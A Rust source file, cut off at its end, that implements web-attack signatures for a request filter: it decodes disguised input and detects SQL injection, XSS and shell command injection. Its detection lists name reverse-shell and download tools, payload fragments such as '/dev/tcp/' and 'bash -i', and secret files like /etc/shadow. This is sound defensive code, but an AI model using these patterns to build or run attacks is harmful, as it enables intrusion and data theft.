//! Attack signatures.
//!
//! Three steps, so that rules describe structure and not spellings:
//!  1. take the request apart into values (each query and form parameter, each
//!     JSON string, the path), because an attack lives in one value;
//!  2. undo disguises: repeated percent-encoding, `\u0027`, `&#x6a;`, overlong
//!     UTF-8, `un/**/ion`, `c''at${IFS}/x`, `java\tscript:`;
//!  3. match structure: a small SQL tokenizer looks for a closed quote followed
//!     by logic or a comment, HTML rules look for a tag that runs code, shell
//!     rules for a separator followed by a command.
//!
//! People write about attacks too. A value that reads like prose around the
//! suspicious part is only a look-alike (`Tier::Weak`), whatever it contains.

use std::borrow::Cow;

/// How sure a signature is. `Strong`: acted on at once. `Weak`: also turns up in
/// ordinary text, so the request goes through untouched and only a second weak
/// hit from the same client counts.
#[derive(Clone, Copy, Debug, PartialEq)]
pub enum Tier {
    Strong,
    Weak,
}

pub type Hit = Option<(&'static str, Tier)>;

#[derive(Clone, Copy, PartialEq)]
pub enum BodyKind {
    Form,
    Json,
    /// XML, multipart, plain text
    Other,
}

const MAX_VALUE: usize = 16 * 1024;
const MAX_VALUES: usize = 256;

fn any(t: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| t.contains(n))
}

fn better(a: Hit, b: Hit) -> Hit {
    match (a, b) {
        (Some((_, Tier::Strong)), _) | (_, None) => a,
        (_, Some((_, Tier::Strong))) | (None, _) => b,
        _ => a,
    }
}

// ---------- step 2: undo disguises ----------

fn hex2(b: &[u8], i: usize) -> Option<u8> {
    let h = |c: u8| (c as char).to_digit(16);
    Some((h(*b.get(i)?)? * 16 + h(*b.get(i + 1)?)?) as u8)
}

fn hex4(b: &[u8], i: usize) -> Option<char> {
    char::from_u32(((hex2(b, i)? as u32) << 8) | hex2(b, i + 2)? as u32)
}

fn push(out: &mut Vec<u8>, c: char) {
    // full-width forms (＜ ． ／) read as their ASCII originals
    let c = match c as u32 {
        n @ 0xff01..=0xff5e => char::from_u32(n - 0xfee0).unwrap_or(c),
        0x2215 | 0x2044 => '/',
        _ => c,
    };
    out.extend_from_slice(c.encode_utf8(&mut [0; 4]).as_bytes());
}

const ENTITIES: &[(&str, u8)] = &[("lt", b'<'), ("gt", b'>'), ("quot", b'"'), ("apos", b'\''), ("amp", b'&'), ("colon", b':'), ("lpar", b'('),
    ("rpar", b')'), ("tab", b'\t'), ("newline", b'\n'), ("sol", b'/'), ("bsol", b'\\'), ("lbrace", b'{'), ("lcub", b'{'), ("dollar", b'$'), ("nbsp", b' ')];

/// One round of decoding everything a server, browser or shell might decode.
/// Returns None when nothing changed.
fn decode_once(s: &str) -> Option<String> {
    let b = s.as_bytes();
    if !b.iter().any(|c| matches!(c, b'%' | b'&' | b'\\')) {
        return None;
    }
    let mut out: Vec<u8> = Vec::with_capacity(b.len());
    let mut i = 0;
    let mut changed = false;
    while i < b.len() {
        let took = match b[i] {
            b'%' => {
                if matches!(b.get(i + 1), Some(b'u' | b'U')) {
                    hex4(b, i + 2).map(|c| { push(&mut out, c); 6 })
                } else {
                    hex2(b, i + 1).map(|v| {
                        // overlong UTF-8: %c0%ae is '.', %c0%af is '/', %c1%9c is '\'
                        if let (0xc0 | 0xc1, Some(b'%'), Some(v2)) = (v, b.get(i + 3), hex2(b, i + 4)) {
                            out.push(((v & 1) << 6) | (v2 & 0x3f));
                            return 6;
                        }
                        out.push(v);
                        3
                    })
                }
            }
            b'\\' => match b.get(i + 1) {
                Some(b'u') if b.get(i + 2) == Some(&b'{') => {
                    let end = b[i + 3..].iter().take(7).position(|c| *c == b'}');
                    end.and_then(|e| u32::from_str_radix(std::str::from_utf8(&b[i + 3..i + 3 + e]).ok()?, 16).ok().and_then(char::from_u32).map(|c| (c, e)))
                        .map(|(c, e)| { push(&mut out, c); e + 4 })
                }
                Some(b'u') => hex4(b, i + 2).map(|c| { push(&mut out, c); 6 }),
                Some(b'x') => hex2(b, i + 2).map(|v| { out.push(v); 4 }),
                _ => None,
            },
            b'&' => entity(b, i, &mut out),
            _ => None,
        };
        match took {
            Some(n) => {
                changed = true;
                i += n;
            }
            None => {
                out.push(b[i]);
                i += 1;
            }
        }
    }
    changed.then(|| String::from_utf8_lossy(&out).into_owned())
}

fn entity(b: &[u8], i: usize, out: &mut Vec<u8>) -> Option<usize> {
    let rest = &b[i + 1..];
    if rest.first() == Some(&b'#') {
        let hex = matches!(rest.get(1), Some(b'x' | b'X'));
        let start = if hex { 2 } else { 1 };
        let n = rest[start..].iter().take(9).take_while(|c| if hex { c.is_ascii_hexdigit() } else { c.is_ascii_digit() }).count();
        let v = u32::from_str_radix(std::str::from_utf8(&rest[start..start + n]).ok()?, if hex { 16 } else { 10 }).ok()?;
        push(out, char::from_u32(v)?);
        let end = start + n;
        return Some(1 + end + usize::from(rest.get(end) == Some(&b';')));
    }
    let n = rest.iter().take(8).take_while(|c| c.is_ascii_alphabetic()).count();
    if n < 2 || rest.get(n) != Some(&b';') {
        return None;
    }
    let (_, c) = ENTITIES.iter().find(|(name, _)| rest[..n].eq_ignore_ascii_case(name.as_bytes()))?;
    out.push(*c);
    Some(n + 2)
}

fn canonical(s: &str) -> String {
    let mut t = Cow::Borrowed(s);
    for _ in 0..4 {
        match decode_once(&t) {
            Some(d) => t = Cow::Owned(d),
            None => break,
        }
    }
    let mut t = t.into_owned();
    t.make_ascii_lowercase();
    if t.contains('\0') {
        t.retain(|c| c != '\0');
    }
    t
}

/// `un/**/ion` -> `un ion`, `/*!50000select*/` -> ` select `
fn without_sql_comments(t: &str) -> Cow<'_, str> {
    if !t.contains("/*") {
        return Cow::Borrowed(t);
    }
    let mut out = String::with_capacity(t.len());
    let mut rest = t;
    while let Some(p) = rest.find("/*") {
        out.push_str(&rest[..p]);
        let body = &rest[p + 2..];
        let Some(e) = body.find("*/") else {
            // an open comment cuts off the rest of the query: keep it as one
            out.push_str("/*");
            return Cow::Owned(out);
        };
        out.push(' ');
        if let Some(live) = body[..e].strip_prefix('!') {
            out.push_str(live.trim_start_matches(|c: char| c.is_ascii_digit()));
            out.push(' ');
        }
        rest = &body[e + 2..];
    }
    out.push_str(rest);
    Cow::Owned(out)
}

/// `c''at`, `c\at`, `w^ho^ami`, `$@`, `${ifs}`, `{cat,/etc/x}` as the shell reads them.
fn shell_view(t: &str) -> Cow<'_, str> {
    if !any(t, &["\\", "''", "\"\"", "^", "$ifs", "${ifs", "$@", "$*", "{"]) {
        return Cow::Borrowed(t);
    }
    let mut s = t.replace("${ifs}", " ").replace("$ifs$9", " ").replace("$ifs", " ").replace("''", "").replace("\"\"", "").replace("$@", "").replace("$*", "");
    s.retain(|c| c != '\\' && c != '^');
    Cow::Owned(s)
}

// ---------- prose or payload ----------

/// How many ordinary words the value has (letters only, set between spaces,
/// not SQL, shell or code words).
fn plain_words(t: &str) -> usize {
    const CODE: &[&str] = &["select", "union", "from", "where", "and", "order", "group", "having", "like", "insert", "into", "values", "update", "set",
        "delete", "drop", "table", "exec", "execute", "declare", "waitfor", "delay", "null", "case", "when", "then", "else", "end", "count", "distinct",
        "limit", "sleep", "between", "not", "cast", "varchar", "char", "begin", "true", "false", "all", "exists", "rownum", "users", "user", "password",
        "echo", "cat", "wget", "curl", "bash", "ping", "print", "test", "alert", "contenteditable", "autofocus", "draggable", "svg", "script", "img",
        "div", "onload", "onerror", "tabindex", "infinite", "color", "red", "ease", "animation", "transition", "system", "public", "encoding", "version"];
    // text inside <...> and {...} is markup
    let mut n = 0;
    let mut depth = 0i32;
    for w in t.split_ascii_whitespace() {
        let open = w.bytes().filter(|c| matches!(c, b'<' | b'{')).count() as i32;
        let close = w.bytes().filter(|c| matches!(c, b'>' | b'}')).count() as i32;
        let core = w.trim_end_matches(['.', ',', '?', '!', ':']);
        if depth <= 0 && open == 0 && core.len() >= 3 && core.chars().all(|c| c.is_alphabetic() || c == '-') && !CODE.contains(&core) {
            n += 1;
        }
        depth = (depth + open - close).max(0);
    }
    n
}

// ---------- SQL ----------

#[derive(Clone, Copy, Debug, PartialEq)]
enum T<'a> {
    Num,
    Str,
    Word(&'a str),
    /// a word directly followed by `(`
    Func(&'a str),
    Cmp,
    Op,
    Pipe,
    Open,
    Close,
    Semi,
    Comma,
    Comment,
}

fn is_word(c: u8) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, b'_' | b'$' | b'@' | b'.') || c >= 0x80
}

fn sql_tokens<'a>(t: &'a str, max: usize, out: &mut Vec<T<'a>>) {
    out.clear();
    let b = t.as_bytes();
    let mut i = 0;
    while i < b.len() && out.len() < max {
        let c = b[i];
        let two = b.get(i + 1).copied().unwrap_or(0);
        match c {
            _ if c.is_ascii_whitespace() => i += 1,
            b'\'' | b'"' => {
                let end = b[i + 1..].iter().position(|x| *x == c).map(|p| i + 1 + p);
                out.push(T::Str);
                i = end.map(|e| e + 1).unwrap_or(b.len());
            }
            b'`' => i += 1,
            // (`"x" --details` is a command-line option)
            b'-' if two == b'-' && !(i > 0 && b[i - 1] == b' ' && b.get(i + 2).is_some_and(|c| c.is_ascii_alphabetic())) => {
                out.push(T::Comment);
                return;
            }
            b'/' if two == b'*' => {
                out.push(T::Comment);
                return;
            }
            // '#' cuts the query off when it ends the value or isn't "#1 song"
            b'#' if !two.is_ascii_alphanumeric() => {
                out.push(T::Comment);
                return;
            }
            b'(' => {
                if let Some(T::Word(w)) = out.last().copied() {
                    if !matches!(w, "or" | "and" | "xor" | "select" | "union" | "in" | "like" | "not" | "where" | "having" | "by" | "from" | "all" | "when" | "then" | "values" | "between" | "rlike" | "regexp") {
                        *out.last_mut().unwrap() = T::Func(w);
                    }
                }
                out.push(T::Open);
                i += 1;
            }
            b')' => { out.push(T::Close); i += 1 }
            b';' => { out.push(T::Semi); i += 1 }
            b',' => { out.push(T::Comma); i += 1 }
            b'|' if two == b'|' => { out.push(T::Pipe); i += 2 }
            b'&' if two == b'&' => { out.push(T::Word("and")); i += 2 }
            b'=' | b'<' | b'>' | b'!' => {
                out.push(T::Cmp);
                while i < b.len() && matches!(b[i], b'=' | b'<' | b'>' | b'!') { i += 1 }
            }
            _ if c.is_ascii_digit() => {
                let s = i;
                while i < b.len() && (b[i].is_ascii_alphanumeric() || b[i] == b'.') {
                    // "1or": the number ends where a keyword starts
                    if i > s && b[s..i].iter().all(u8::is_ascii_digit) && ["or", "and", "union"].iter().any(|k| t[i..].starts_with(k)) { break }
                    i += 1;
                }
                out.push(T::Num);
            }
            _ if is_word(c) => {
                let s = i;
                while i < b.len() && is_word(b[i]) { i += 1 }
                out.push(T::Word(&t[s..i]));
            }
            _ => { out.push(T::Op); i += 1 }
        }
    }
}

const SQL_FUNCS: &[&str] = &["sleep", "benchmark", "pg_sleep", "extractvalue", "updatexml", "load_file", "xp_cmdshell", "utl_inaddr.get_host_address",
    "utl_inaddr.get_host_name", "utl_http.request", "dbms_pipe.receive_message", "dbms_lock.sleep", "user_lock.sleep", "dbms_utility.sqlid_to_sqlhash",
    "gtid_subset", "gtid_subtract", "randomblob", "sys_eval", "sys_exec", "lo_import", "xmltype", "ctxsys.drithsx.sn", "group_concat", "bitcount", "waitfor",
    "pg_read_file", "query_to_xml", "database_to_xml", "json_keys", "procedure", "elt", "make_set", "generate_series", "like_regex"];
const SQL_NAMES: &[&str] = &["information_schema", "sysobjects", "syscolumns", "sqlite_master", "pg_catalog", "pg_shadow", "mysql.user", "@@version",
    "@@hostname", "@@datadir", "all_tables", "user_tables", "sys.user$", "xp_cmdshell", "xp_dirtree", "xp_regread", "sp_oacreate", "sp_executesql", "sp_password", "msysaccessobjects"];

fn sql_keywords(k: &[T]) -> Hit {
    let strong = Some(("sqli", Tier::Strong));
    let weak = Some(("sqli", Tier::Weak));
    let mut found: Hit = None;
    for i in 0..k.len() {
        let next = |n: usize| k.get(i + n).copied();
        match k[i] {
            T::Word("union") => {
                let mut j = i + 1;
                while matches!(k.get(j), Some(T::Word("all" | "distinct") | T::Open)) { j += 1 }
                if k.get(j) == Some(&T::Word("select")) {
                    // "union all vs union select" is a question; a payload goes on with columns
                    let columns = matches!(k.get(j + 1), Some(T::Num | T::Str | T::Func(_) | T::Open | T::Op))
                        || matches!(k.get(j + 2), Some(T::Comma)) || k[j..].iter().any(|x| matches!(x, T::Word("from" | "null")));
                    if columns { return strong }
                    found = weak;
                }
            }
            T::Func(f) if SQL_FUNCS.contains(&f) => {
                // sleep(5) is SQL; "sleep(well)" isn't
                if f == "sleep" && matches!(next(2), Some(T::Word(w)) if !w.contains("time")) { continue }
                if next(2).is_some_and(|x| x != T::Close) {
                    return strong;
                }
            }
            T::Word(w) if matches!(w.as_bytes()[0], b'i' | b's' | b'p' | b'm' | b'@' | b'a' | b'u' | b'x') && w.len() > 7 && SQL_NAMES.iter().any(|n| w.starts_with(n)) => {
                if k.len() > 2 { return strong }
                found = better(found, weak);
            }
            T::Word("having") if matches!((next(1), next(2)), (Some(T::Num | T::Str), Some(T::Cmp))) => return strong,
            T::Word("case") if next(1) == Some(T::Word("when")) => {
                let r = &k[i..];
                if r.contains(&T::Cmp) && r.contains(&T::Word("then")) { return strong }
            }
            T::Word("exec" | "execute") if matches!(next(1), Some(T::Word(w) | T::Func(w)) if w.starts_with("xp_") || w.starts_with("sp_") || w.starts_with("master.")) => return strong,
            T::Word("waitfor") if matches!(next(1), Some(T::Word("delay" | "time"))) => return strong,
            T::Word("into") if matches!(next(1), Some(T::Word("outfile" | "dumpfile"))) => return strong,
            // a subquery: (select ...
            T::Word("select") if i > 0 && k[i - 1] == T::Open => {
                if k[i + 1..].iter().any(|x| matches!(x, T::Word("from" | "case" | "when") | T::Func(_) | T::Num)) { return strong }
                found = better(found, weak);
            }
            T::Semi => {
                let two = (next(1), next(2));
                match two {
                    (Some(T::Word("drop")), Some(T::Word("table" | "database" | "user" | "view")))
                    | (Some(T::Word("insert")), Some(T::Word("into")))
                    | (Some(T::Word("delete")), Some(T::Word("from")))
                    | (Some(T::Word("waitfor" | "shutdown" | "declare")), _)
                    | (Some(T::Word("create" | "alter")), Some(T::Word("table" | "user" | "function" | "procedure" | "login" | "database")))
                    | (Some(T::Word("exec" | "execute") | T::Func("exec" | "execute")), Some(_)) => return strong,
                    (Some(T::Word("select")), Some(T::Num | T::Str | T::Func(_) | T::Op | T::Open)) => return strong,
                    (Some(T::Word("select" | "update" | "begin")), _) if k[i..].iter().any(|x| matches!(x, T::Word("from" | "set" | "end"))) => return strong,
                    _ => {}
                }
            }
            _ => {}
        }
    }
    found
}

fn logic(t: &T) -> bool {
    matches!(t, T::Word("or" | "and" | "xor") | T::Pipe)
}

fn compare(t: &T) -> bool {
    matches!(t, T::Cmp | T::Word("like" | "rlike" | "regexp" | "between" | "in" | "is"))
}

fn sql(t: &str) -> Hit {
    let t = without_sql_comments(t);
    let t = t.as_ref();
    let strong = Some(("sqli", Tier::Strong));
    let mut found: Hit = None;
    let mut k: Vec<T> = Vec::with_capacity(32);

    // As it stands: keywords and functions that need SQL syntax around them.
    sql_tokens(t, 400, &mut k);
    let h = sql_keywords(&k);
    if h == strong { return strong }
    found = better(found, h);
    // [1] or 1=1, 'x' or 'a'='a' — literals compared after logic
    found = better(found, tautology(&k));

    // The value breaks out of a quoted string: look at what follows the quote.
    let doubled;
    let t = if t.contains("\"\"") {
        doubled = t.replace("\"\"", "\"");
        doubled.as_str()
    } else { t };
    for q in ['\'', '"'] {
        let mut from = 0;
        for _ in 0..3 {
            let Some(p) = t[from..].find(q) else { break };
            from += p + 1;
            let rest = &t[from..];
            sql_tokens(rest, 80, &mut k);
            let p: Vec<T> = k.iter().copied().filter(|x| !matches!(x, T::Open | T::Close)).take(24).collect();
            let r = better(after_quote(&p, rest), sql_keywords(&k));
            if r == strong { return strong }
            found = better(found, r);
        }
    }
    found
}

fn operand(t: &T) -> bool {
    matches!(t, T::Num | T::Str | T::Func(_) | T::Word(_))
}

/// What follows a closed quote.
fn after_quote(p: &[T], rest: &str) -> Hit {
    let strong = Some(("sqli", Tier::Strong));
    match p.first() {
        // admin'--   x')#   x'/*
        Some(T::Comment) => {
            // "the dogs' -- all three" goes on after the dashes
            let tail = rest.trim_start_matches([' ', ')', '-', '#', '/', '*']);
            if tail.split_ascii_whitespace().count() > 3 { Some(("sqli", Tier::Weak)) } else { strong }
        }
        Some(T::Semi) if matches!(p.get(1), Some(T::Comment | T::Word("drop" | "insert" | "delete" | "exec" | "execute" | "select" | "update" | "shutdown" | "begin" | "declare" | "if"))) => strong,
        Some(l) if logic(l) => {
            let mut i = 1;
            while p.get(i) == Some(&T::Word("not")) { i += 1 }
            let (Some(a), b) = (p.get(i), p.get(i + 1)) else { return None };
            if !operand(a) { return None }
            let literal = matches!(a, T::Num | T::Str | T::Func(_) | T::Word("true" | "false" | "null"));
            match b {
                Some(x) if compare(x) && p.get(i + 2).is_some_and(operand) => strong,
                // ' or 1 --    ' or ''   '||'x
                None | Some(T::Comment | T::Semi) if literal => strong,
                Some(x) if literal && (logic(x) || matches!(x, T::Op)) => strong,
                _ if literal && matches!(l, T::Pipe) => strong,
                // ' and substring(password/text(),1,1)='7
                _ if matches!(a, T::Func(_)) && p[i..].contains(&T::Cmp) => strong,
                _ => None,
            }
        }
        // x' like '%   x' in (...)   x'='x
        Some(T::Word("like" | "rlike" | "regexp" | "between")) if matches!(p.get(1), Some(T::Str | T::Num)) => strong,
        Some(T::Cmp) if matches!(p.get(1), Some(T::Num)) && matches!(p.get(2), None | Some(T::Comment)) && !rest.contains(['<', '>']) => strong,
        Some(T::Word("order" | "group")) if p.get(1) == Some(&T::Word("by")) && matches!(p.get(2), Some(T::Num | T::Word(_))) => strong,
        Some(T::Word("having")) if matches!(p.get(1), Some(T::Num | T::Str)) => strong,
        Some(T::Word("limit" | "procedure")) if matches!(p.get(1), Some(T::Num | T::Func(_))) => strong,
        // '+sleep(5)+'
        Some(T::Op) if matches!(p.get(1), Some(T::Func(f)) if SQL_FUNCS.contains(f) || matches!(*f, "char" | "concat" | "ascii" | "substring" | "version" | "database" | "user")) => strong,
        _ => None,
    }
}

/// `or 1=1` with literals on both sides. The whole value: a payload. Inside
/// other text: a look-alike.
fn tautology(k: &[T]) -> Hit {
    let p: Vec<T> = k.iter().copied().filter(|x| !matches!(x, T::Open | T::Close)).collect();
    for (i, x) in p.iter().enumerate() {
        if !logic(x) { continue }
        let mut j = i + 1;
        while p.get(j) == Some(&T::Word("not")) { j += 1 }
        let lit = |n: usize| matches!(p.get(n), Some(T::Num | T::Str));
        let boolean = matches!(p.get(j), Some(T::Word("true" | "false"))) && matches!(p.get(j + 1), None | Some(T::Comment | T::Semi));
        if !boolean && !(lit(j) && p.get(j + 1).is_some_and(compare) && lit(j + 2)) { continue }
        let end = if boolean { j + 1 } else { j + 3 };
        let ends = matches!(p.get(end), None | Some(T::Comment | T::Semi)) || p.get(end).is_some_and(logic) || matches!(p.get(end), Some(T::Word("limit" | "order" | "group" | "having")));
        let cut = matches!(p.get(end), Some(T::Comment | T::Semi));
        let starts = i == 0 || (i == 1 && cut) || (i <= 2 && !matches!(p[i - 1], T::Word(_)) ) || matches!(p[i - 1], T::Num | T::Str);
        if ends && starts { return Some(("sqli", Tier::Strong)) }
        return Some(("sqli", Tier::Weak));
    }
    None
}

// ---------- HTML / script ----------

fn xss(t: &str) -> Hit {
    let strong = Some(("xss", Tier::Strong));
    let mut found: Hit = None;
    let b = t.as_bytes();
    for (p, _) in t.match_indices('<') {
        let mut i = p + 1;
        while matches!(b.get(i), Some(b'/' | b' ' | b'?' | b'!')) { i += 1 }
        let s = i;
        while i < b.len() && (b[i].is_ascii_alphanumeric() || matches!(b[i], b':' | b'-')) { i += 1 }
        let name = &t[s..i];
        if name.is_empty() || !name.as_bytes()[0].is_ascii_alphabetic() || (i < b.len() && !matches!(b[i], b' ' | b'\t' | b'\n' | b'\r' | 12 | 11 | b'/' | b'>' | b'"' | b'\'' | b'<')) { continue }
        let tag = &t[i..];
        if handler(tag) { return strong }
        let end = tag.find('>').unwrap_or(tag.len());
        let attrs = &tag[..end];
        if script_url(attrs) { return strong }
        match name {
            "script" => {
                // <script src=…, <script>code — not a mention of the <script> tag
                let code = tag.get(end + 1..).unwrap_or("").trim_start();
                if attrs.contains("src") || (!code.is_empty() && code.contains(['(', '=', '`', ';'])) { return strong }
                found = better(found, Some(("xss", Tier::Weak)));
            }
            "iframe" | "object" | "embed" | "applet" | "frame" | "frameset" | "base" | "portal" if any(attrs, &["src", "data", "href", "code"]) => return strong,
            "meta" if attrs.contains("http-equiv") => return strong,
            "link" if attrs.contains("href") && any(attrs, &["stylesheet", "import", "http", "//"]) => return strong,
            "import" if any(attrs, &["namespace", "implementation"]) => return strong,
            "style" if any(tag, &["@import", "expression(", "javascript:", "behavior:", "-moz-binding"]) => return strong,
            "svg" | "math" if any(tag, &["attributename=href", "attributename=\"href", "attributename='href", "attributename=xlink", "attributename=\"xlink", "href=\"data:", "href=data:", "href='data:", "<foreignobject", "<maction"]) => return strong,
            _ => {}
        }
        if attrs.contains("style") && any(attrs, &["expression(", "behavior:", "-moz-binding", "javascript:"]) { return strong }
    }
    // breaking out of an attribute: " onmouseover=alert(1) x="
    for q in ['"', '\''] {
        for (p, _) in t.match_indices(q).take(40) {
            let rest = &t[p + 1..];
            let r = rest.trim_start_matches([' ', '/', '\t', '\n', '>']);
            if r.len() < rest.len() && r.starts_with("on") && handler_at(r) { return strong }
        }
    }
    // a value that is a script URL
    let head = t.trim_start();
    if script_scheme(head) { return strong }
    let calls = (t.contains('(') || t.contains('`')) && ["alert", "prompt", "confirm"].iter().any(|f| t.match_indices(f).any(|(i, _)| {
        let r = &t[i + f.len()..];
        r.starts_with('`') && !r.starts_with("`]") || r.starts_with('(') && !r.starts_with("()`") && !r.starts_with("()\"")
    }));
    if any(t, &["{{constructor.", "constructor.constructor(", "$eval.constructor", "document.cookie", "document.write(", "window.location=", "string.fromcharcode(", "eval(atob("])
        || (calls && t.len() < 400)
    {
        // code that only makes sense when it runs in a page
        let whole = plain_words(t) < 2;
        found = better(found, Some(("xss", if whole { Tier::Strong } else { Tier::Weak })));
    }
    found
}

/// `onxyz=` at the start of `r`
fn handler_at(r: &str) -> bool {
    let b = r.as_bytes();
    let mut j = 2;
    while j < b.len() && b[j].is_ascii_alphabetic() { j += 1 }
    if !(5..=30).contains(&j) { return false }
    while j < b.len() && (b[j].is_ascii_whitespace() || b[j] < 32) { j += 1 }
    b.get(j) == Some(&b'=')
}

/// An event handler among a tag's attributes (quotes may hide the tag's end, so look a little past it).
fn handler(tag: &str) -> bool {
    let b = tag.as_bytes();
    let limit = tag.find('<').unwrap_or(tag.len());
    for (q, _) in tag[..limit].match_indices("on") {
        if q > 0 && (b[q - 1].is_ascii_whitespace() || matches!(b[q - 1], b'/' | b'"' | b'\'' | 11 | 12)) && handler_at(&tag[q..]) { return true }
    }
    false
}

/// `javascript:` & co., with whitespace and control characters inside ignored as browsers do.
fn script_scheme(v: &str) -> bool {
    if !matches!(v.as_bytes().first(), Some(b'j' | b'v' | b'd' | b'l')) { return false }
    let s: String = v.chars().filter(|c| !c.is_whitespace() && !c.is_control()).take(64).collect();
    for p in ["javascript:", "vbscript:", "livescript:"] {
        if let Some(code) = s.strip_prefix(p) {
            return !code.is_empty() && !code.starts_with("void(0") && !code.starts_with("history.") && code.contains(['(', '=', '`', '/', '%', '+', ';', '.']);
        }
    }
    s.starts_with("data:text/html") || s.starts_with("data:image/svg+xml") && s.contains("script")
}

/// A script URL as an attribute value.
fn script_url(attrs: &str) -> bool {
    attrs.match_indices(['=', '(']).any(|(p, _)| script_scheme(attrs[p + 1..].trim_start_matches([' ', '"', '\'', '`', '\t', '\n', '\r'])))
}

// ---------- shell ----------

/// Commands an injection starts with. The second list are also everyday words
/// ("; more", "| sort", "& find"), so they need a shell-looking argument.
const COMMANDS: &[&str] = &["cat", "id", "whoami", "uname", "wget", "curl", "bash", "sh", "zsh", "ksh", "dash", "nc", "ncat", "netcat", "ping", "nslookup",
    "dig", "ifconfig", "ipconfig", "netstat", "powershell", "pwsh", "cmd", "cmd.exe", "python", "python2", "python3", "perl", "ruby", "php", "busybox", "chmod",
    "chown", "tftp", "telnet", "ls", "pwd", "ps", "env", "printenv", "systeminfo", "tasklist", "certutil", "bitsadmin", "mshta", "rundll32", "regsvr32", "iwr", "iex",
    "wmic", "socat", "openssl", "base64", "xxd", "crontab", "sudo", "phpinfo"];
const COMMON: &[&str] = &["echo", "sleep", "rm", "mv", "cp", "ln", "dir", "type", "net", "find", "grep", "awk", "sed", "head", "tail", "more", "less", "sort", "touch",
    "vi", "vim", "nano", "ssh", "scp", "tar", "zip", "unzip", "node", "gcc", "mount", "who", "host", "ftp", "time", "timeout", "nohup", "exec", "printf", "reg", "regedit", "tee", "expr", "whois", "lsof", "su", "kill", "htop", "top", "dd"];

/// A command at the start of `s` that looks run, not mentioned: Strong, or Weak.
fn command(s: &str) -> Option<Tier> {
    let s = s.trim_start_matches([' ', '\t', '(', '{', '"', '\'', '!', '\r']);
    // /bin/cat, /usr/bin/id, c:\windows\system32\cmd.exe
    let (path, s2) = ["/usr/local/bin/", "/usr/bin/", "/usr/sbin/", "/bin/", "/sbin/", "c:/windows/system32/"].iter()
        .find_map(|p| s.strip_prefix(p).map(|r| (true, r))).unwrap_or((false, s));
    let n = s2.bytes().take_while(|c| c.is_ascii_alphanumeric() || *c == b'.' || *c == b'_').count();
    let (w, rest) = s2.split_at(n);
    if n == 0 { return None }
    let known = COMMANDS.contains(&w);
    if !known && !COMMON.contains(&w) { return None }
    let gap = rest.starts_with([' ', '\t', '<', '>', ',']);
    let arg = rest.trim_start_matches([' ', '\t', ',', '"', '\'']);
    let b = arg.as_bytes();
    if arg.is_empty() {
        return Some(if known || path { Tier::Strong } else { Tier::Weak });
    }
    if !gap {
        // `id`   id;   id|   $(id)
        return if matches!(rest.as_bytes()[0], b';' | b'|' | b'&' | b'`' | b')' | b'\n' | b'#' | b'"' | b'\'' | b'}' | b'$') { Some(if known || path { Tier::Strong } else { Tier::Weak }) } else { None };
    }
    let word_end = b.iter().take_while(|c| !c.is_ascii_whitespace()).count();
    let a = &arg[..word_end];
    let argish = matches!(b[0], b'-' | b'/' | b'$' | b'`' | b'|' | b';' | b'&' | b'>' | b'<' | b'~' | b'#' | b'[' | b'*' | b'%' | b')') || a.starts_with("..")
        || b[0].is_ascii_digit() || a.contains("://") || a.contains('/') || a.contains("$(") || (known && a.contains('.') && !a.ends_with('.') && !a.contains('('));
    if path || argish || (w == "echo" && any(rest, &["$(", "`", "|", ">"])) { return Some(Tier::Strong) }
    // "; for the crown", "| sort by price": words
    known.then_some(Tier::Weak)
}

/// Markdown's `code spans` say what a command is, they don't run it. A span
/// stands on its own (space or line edge on both sides); an injected one is glued
/// to a value (`host=1.1.1.1`id``) or is the whole value and short.
fn without_code_spans(t: &str) -> Cow<'_, str> {
    if t.matches('`').count() < 2 { return Cow::Borrowed(t) }
    let whole = t.trim();
    if whole.len() < 40 && whole.starts_with('`') && whole.ends_with('`') && whole.matches('`').count() == 2 && !whole.contains("{{")
        && ["id", "whoami", "cat ", "sleep ", "curl http", "wget http", "nslookup ", "ping ", "nc ", "uname", "ls"].iter().any(|c| whole[1..].starts_with(c)) {
        return Cow::Borrowed(t);
    }
    let mut out = String::with_capacity(t.len());
    let mut rest = t;
    while let Some(p) = rest.find('`') {
        let alone = rest[..p].is_empty() && out.is_empty() || rest[..p].ends_with([' ', '\n', '(', '[', '|', '"', '*']) || (rest[..p].is_empty() && out.ends_with(' '));
        let Some(e) = rest[p + 1..].find('`').filter(|_| alone) else {
            out.push_str(&rest[..p + 1]);
            rest = &rest[p + 1..];
            continue;
        };
        out.push_str(&rest[..p]);
        out.push(' ');
        rest = &rest[p + 1 + e + 1..];
    }
    out.push_str(rest);
    Cow::Owned(out)
}

fn shell(t: &str) -> Hit {
    let t = shell_view(t);
    let t = t.as_ref();
    // ```bash … ``` is someone's documentation
    if t.contains("```") { return None }
    let t = without_code_spans(t);
    let t = t.as_ref();
    let mut found: Hit = None;
    let b = t.as_bytes();
    let lines = t.bytes().filter(|c| *c == b'\n').count();
    for i in 0..b.len() {
        let start = match b[i] {
            b';' | b'|' | b'&' | b'`' => i + 1,
            // a line break separates commands, but also lines of text and code
            b'\n' if lines <= 3 => i + 1,
            b'$' if b.get(i + 1) == Some(&b'(') && b.get(i + 2) != Some(&b'(') => i + 2,
            b'<' | b'>' if b.get(i + 1) == Some(&b'(') => i + 2,
            _ => continue,
        };
        let mut s = &t[start..];
        s = s.trim_start_matches(['|', '&', ';']);
        match command(s) {
            Some(Tier::Strong) => return Some(("cmd_injection", Tier::Strong)),
            Some(Tier::Weak) if !matches!(b[i], b'&' | b'\n' | b'`') => found = better(found, Some(("cmd_injection", Tier::Weak))),
            _ => {}
        }
    }
    if t.contains(['/', '-', '(']) && any(t, &["/dev/tcp/", "/bin/sh -", "/bin/bash -", "invoke-expression", "invoke-webrequest", "downloadstring(", "new-object net.webclient", "bash -i", "nc -e", "cmd.exe /c", "cmd /c"]) {
        return Some(("cmd_injection", Tier::Strong));
    }
    if !t.contains('$') { return found }
    // [ 7 -ne $(…)   str=$(…)   $((41+1))
    if any(t, &["$((", " -ne ${", " -eq ${"]) && any(t, &["echo", "expr", "sleep", "str"]) { return Some(("cmd_injection", Tier::Strong)) }
    found
}

// ---------- files ----------

const SECRET_FILES: &[&str] = &["etc/passwd", "etc/shadow", "/tmp/sess_", "/var/mail/", "/var/adm/", "/var/spool/cron", "/etc/group", "/etc/hosts", "/etc/issue", "/etc/master.passwd", "/etc/sudoers", "/etc/crontab", "/proc/self/",
